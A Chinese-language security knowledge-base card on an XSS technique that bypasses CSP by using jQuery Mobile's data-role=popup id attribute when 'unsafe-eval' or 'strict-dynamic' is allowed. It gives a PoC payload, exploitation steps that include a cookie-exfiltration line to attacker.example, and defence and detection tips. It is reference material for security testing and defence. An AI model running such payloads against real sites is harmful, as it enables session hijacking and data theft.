---
id: web-generic-xss-csp-unsafe-eval-jquery-mobile-popup-id-gadget
title: CSP 含 unsafe-eval 或 strict-dynamic 时用 jQuery Mobile 的 data-role=popup id 属性吞入 script 绕过 CSP
type: scenario
domain: web
path: web/generic/xss
technique: csp-unsafe-eval-jquery-mobile-popup-id-gadget
tags:
- xss
- csp
- csp-bypass
- jquery-mobile
- gadget
- unsafe-eval
- strict-dynamic
- dom-xss
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:47:52+08:00'
  notes: 已对照原文核对：jQuery Mobile + CSP 含 unsafe-eval 或 strict-dynamic 时 <div data-role=popup id='<script>alert(1)</script>'> 的 exp 与原文一致；原文仅一行 exp 无截图，卡内已标 confidence low 并要求现场复测；无 CVE、无版本；dedup related 候选 sink 不同。
url: /docs/web/generic/xss/web-generic-xss-csp-unsafe-eval-jquery-mobile-popup-id-gadget/
draft: false
kb_aliases:
- jQuery Mobile popup CSP bypass
- data-role=popup id script
- jquery-mobile gadget CSP
- popup id XSS
---

## 一句话结论

当页面使用了 jQuery Mobile 库，且 CSP 的 `script-src` 含有 `'unsafe-eval'` 或 `'strict-dynamic'` 时，向页面注入 `<div data-role=popup id='<script>alert(1)</script>'></div>`：jQuery Mobile 的 popup 组件会把 `id` 属性值带入其 HTML/选择器处理流程，其中的 `<script>` 节点被 jQuery 求值执行，从而在受限 CSP 下执行任意 JS。

## 原理

- **jQuery Mobile popup 的 id 属性被当作 HTML 处理**：`data-role=popup` 元素初始化时，jQuery Mobile 会读取该元素的 `id` 等属性来生成/定位弹出层内容；当 `id` 里带 `<script>...</script>` 时，这段内容会进入 jQuery 的 HTML 解析路径生成 script 节点。原文给出的 exp 即此结构：
  `<div data-role=popup id='<script>alert(1)</script>'></div>`
- **CSP 侧为什么放行**：jQuery 对 HTML 字符串中的 `<script>` 通常走内部 `globalEval`/`eval`/`new Function` 执行——
  - CSP 含 `'unsafe-eval'` 时，允许 `eval`/`Function`，脚本被执行；
  - CSP 含 `'strict-dynamic'` 时，由已受信任的脚本（页面 nonce/hash 允许加载的 jQuery Mobile 库本身）动态创建并插入的 script 节点继承信任，同样会被执行。
- **原文表述**："如果用了 Jquery-mobile 库，且 CSP 中包含 `'unsafe-eval'` 或者 `'strict-dynamic'`，可以用此 exp"。
- **可靠性说明**：原文只给出 exp 与适用条件，未提供本地执行截图，也未展开 jQuery Mobile 版本/内部解析细节；是否成立取决于 jQuery Mobile 版本（旧版本才有该行为）与具体 CSP/浏览器实现，需在目标环境复测，故 confidence 记 low。

## 触发条件

- 目标页面（或其引入的依赖）加载了存在该 popup id 解析行为的旧版 jQuery Mobile；
- CSP `script-src` 包含 `'unsafe-eval'` 或 `'strict-dynamic'`（同时允许 jQuery Mobile 自身脚本被执行）；
- 页面存在 HTML 注入点，能插入自定义 `div` 标签；
- 页面未对 `data-role`/`id` 属性做过滤。

## 利用步骤

1. 观察响应头：CSP 是否含 `'unsafe-eval'` 或 `'strict-dynamic'`；确认页面源码/资源引用了 jQuery Mobile；
2. 在 HTML 注入点放入 `<div data-role=popup id='<script>alert(1)</script>'></div>`；
3. 页面加载后 jQuery Mobile 初始化 popup 组件并处理 id，`alert(1)` 执行即验证成功；
4. 替换为外带 payload（如 `<script>location.href='//attacker.example/?'+document.cookie</script>`）读取 cookie 或页面数据。

## PoC

```html
<div data-role=popup id='<script>alert(1)</script>'></div>
```

## 变体与关联

- 变体：其它 jQuery / jQuery Mobile 组件对属性值做 HTML/选择器拼接时也可能出现同类 DOM XSS gadget；CSP 含 `'unsafe-eval'` 时 jQuery 把注入的 `<script>` 直接转换执行（见关联卡）。
- 关联：[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（`'unsafe-eval'` 下 jQuery 转换 `<script>` + 白名单域 jQuery/youtube.js gadget）、[[web-generic-xss-csp-allowlist-cdn-angularjs-template-injection]]（另一类白名单 CDN 旧库 gadget）、[[web-generic-xss-csp-unsafe-eval-name-externalized-staged-eval]]（unsafe-eval 下的分段求值利用）。
- 边界：CSP 不含 `'unsafe-eval'`/`'strict-dynamic'`、jQuery Mobile 版本已修复该解析行为、页面有严格属性/输入过滤、无 HTML 注入点时，该 exp 不成立。

## 检测与防御

- 防御：CSP 不开 `'unsafe-eval'`，避免使用 `'strict-dynamic'` 放行整个库链；及时升级 jQuery Mobile/jQuery 或移除不必要的前端库；对注入点做 HTML 转义与属性白名单。
- 检测：页面/日志中出现 `data-role=popup` 且 `id` 含 `<script` 或尖括号编码的异常输入；CSP 违规报告中出现与 jQuery eval 相关的 script-src 违规；审计 CSP 是否含 `'unsafe-eval'`/`'strict-dynamic'`。
